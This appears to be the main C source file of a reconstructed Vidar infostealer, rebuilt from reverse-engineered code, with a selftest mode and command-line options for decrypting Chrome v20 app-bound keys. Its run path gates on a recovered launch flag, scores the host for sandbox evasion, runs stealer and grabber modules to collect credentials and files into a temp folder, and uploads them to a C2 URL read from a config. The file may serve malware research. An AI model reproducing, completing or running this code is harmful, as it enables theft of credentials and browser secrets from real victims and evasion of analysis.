#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "c2.h"
#include "evasion.h"
#include "grabber.h"
#include "loader.h"
#include "recon.h"
#include "stealer.h"
#include "util.h"
#include "v20.h"
#include "vm_crypto.h"
#include "vm_data.h"

/* Two recovered verification sites:
 *   1) sub_142337B18: key 4, 12-byte ciphertext -> "--puiyxdrpf9"
 *   2) sub_1422FAE04: key 3,  8-byte ciphertext -> "\nLogin: "           */

static int expect_bytes(const char *label, const unsigned char *got,
                        const char *want, size_t len) {
    if (memcmp(got, want, len) == 0) {
        printf("  [ok]   %s\n", label);
        return 0;
    }
    printf("  [FAIL] %s\n         got : ", label);
    for (size_t i = 0; i < len; ++i) printf("%02x", got[i]);
    printf("\n         want: ");
    for (size_t i = 0; i < len; ++i) printf("%02x", (unsigned char)want[i]);
    printf("\n");
    return 1;
}

static int selftest(void) {
    vm_key keys[8];
    int fails = 0;

    vm_keygen_all(keys);
    printf("[*] bytecode VM, 8 programs\n");
    for (int i = 0; i < 8; ++i) {
        printf("  key %d: ", i);
        for (int j = 0; j < 32; ++j) printf("%02x", keys[i].bytes[j]);
        printf("\n");
    }

    static const char *k0 = "590b22a760062e50ca0d97a55dc462795fca7abe1cccced7000513169fa7a34f";
    unsigned char first[32];
    for (size_t i = 0; i < 32; ++i) {
        unsigned v = 0;
        sscanf(k0 + i * 2, "%2x", &v);
        first[i] = (unsigned char)v;
    }
    fails += expect_bytes("key 0 matches the recovered key ring", keys[0].bytes,
                          (const char *)first, 32);

    uint8_t nonce1[8], plain1[12];
    vm_derive_nonce(g_verify_salt_1, keys[4].bytes, nonce1);
    vm_stream_decrypt(keys[4].bytes, nonce1, g_verify_ct_1, sizeof plain1, plain1);
    fails += expect_bytes("site 1 (key 4) -> launch flag", plain1, "--puiyxdrpf9", 12);

    uint8_t nonce2[8], plain2[8];
    vm_derive_nonce(g_verify_salt_2, keys[3].bytes, nonce2);
    vm_stream_decrypt(keys[3].bytes, nonce2, g_verify_ct_2, sizeof plain2, plain2);
    fails += expect_bytes("site 2 (key 3) -> log line", plain2, "\nLogin: ", 8);

    printf("\n[*] v20 key-blob path\n");
    fails += v20_selftest();

    printf("\n[*] environment (read-only)\n");
    recon_report rr;
    recon_run(&rr);
    char text[1024];
    recon_format(&rr, text, sizeof text);
    printf("%s", text);

    evasion_report er;
    evasion_run(&er);
    printf("  evasion: score=%d  %s\n", er.score, er.detail);

    printf("\n%s: %d failure(s)\n", fails ? "SELFTEST FAILED" : "SELFTEST OK", fails);
    return fails;
}

static void run(void) {
    char work[MAX_PATH];
    GetTempPathA(MAX_PATH, work);
    char suffix[32];
    snprintf(suffix, sizeof suffix, "vidar_%08lx", GetTickCount());
    char staging[MAX_PATH];
    util_join(staging, sizeof staging, work, suffix);
    CreateDirectoryA(staging, NULL);

    recon_report rr;
    recon_run(&rr);
    char text[1024];
    recon_format(&rr, text, sizeof text);
    printf("%s", text);

    evasion_report er;
    evasion_run(&er);
    printf("[*] evasion: score=%d  %s\n", er.score, er.detail);
    if (er.score >= 4) {
        printf("[*] sandbox score too high, stopping\n");
        return;
    }

    steal_report sr;
    stealer_run(staging, &sr);
    printf("%s\n", sr.summary);

    char glog[512] = {0};
    grabber_run(staging, glog, sizeof glog);
    printf("  %s\n", glog);

    char rpath[MAX_PATH];
    util_join(rpath, sizeof rpath, staging, "_recon.txt");
    util_write_file(rpath, text, strlen(text));

    char exe_path[MAX_PATH], exe_dir[MAX_PATH], ini[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, sizeof exe_path);
    util_exe_dir(exe_dir, sizeof exe_dir);
    util_join(ini, sizeof ini, exe_dir, "config.ini");

    c2_config cfg;
    if (!c2_load(exe_path, ini, &cfg)) {
        printf("[*] no c2 config (overlay or config.ini); staged at %s\n", staging);
        printf("[*] nothing sent (offline build)\n");
        return;
    }

    printf("[*] build=%s url=%s\n", cfg.build, cfg.url);
    char err[256] = {0};
    if (c2_send(&cfg, staging, err, sizeof err))
        printf("[*] upload ok: %s\n", cfg.url);
    else
        printf("[*] upload failed: %s\n", err);
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && strcmp(argv[1], "--selftest") == 0) {
        return selftest();
    }
    if (argc > 2 && strcmp(argv[1], "--v20-disp") == 0) {
        v20_blob b;
        if (!v20_load_blob(argv[2], &b)) { printf("blob: failed\n"); return 2; }
        printf("flag=%d has_key=%d\n", b.flag, b.has_key);
        unsigned char key[32];
        if (v20_disp_decrypt(&b, key)) {
            printf("v20 key: ");
            for (int i = 0; i < 32; ++i) printf("%02x", key[i]);
            printf("\n");
            return 0;
        }
        printf("dispatch path failed\n");
        return 3;
    }
    if (argc > 2 && strcmp(argv[1], "--v20-com") == 0) {
        v20_blob b;
        if (!v20_load_blob(argv[2], &b)) {
            printf("blob: failed\n");
            return 2;
        }
        printf("flag=%d has_key=%d\n", b.flag, b.has_key);
        unsigned char key[32];
        if (v20_com_decrypt(&b, key)) {
            printf("v20 key: ");
            for (int i = 0; i < 32; ++i) printf("%02x", key[i]);
            printf("\n");
            return 0;
        }
        printf("service path failed\n");
        return 3;
    }
    if (argc > 2 && strcmp(argv[1], "--v20-test") == 0) {
        char who[128] = {0};
        DWORD wn = sizeof who;
        GetUserNameA(who, &wn);
        HANDLE tok = NULL;
        TOKEN_ELEVATION el = {0};
        DWORD cb = sizeof el;
        int elevated = 0;
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
            GetTokenInformation(tok, TokenElevation, &el, sizeof el, &cb);
            elevated = el.TokenIsElevated != 0;
            CloseHandle(tok);
        }
        printf("user=%s elevated=%d\n", who, elevated);
        unsigned char key[32];
        if (v20_master_key(argv[2], key)) {
            printf("v20 key: ");
            for (int i = 0; i < 32; ++i) printf("%02x", key[i]);
            printf("\n");
            return 0;
        }
        printf("v20: failed (needs elevation + winlogon impersonation, "
               "or no app_bound key in this profile)\n");
        return 2;
    }
    /* Original checks GetCommandLineA for this token and exits without it. */
    if (argc < 2 || strcmp(argv[1], "--puiyxdrpf9") != 0) {
        return 1;
    }
    run();
    return 0;
}
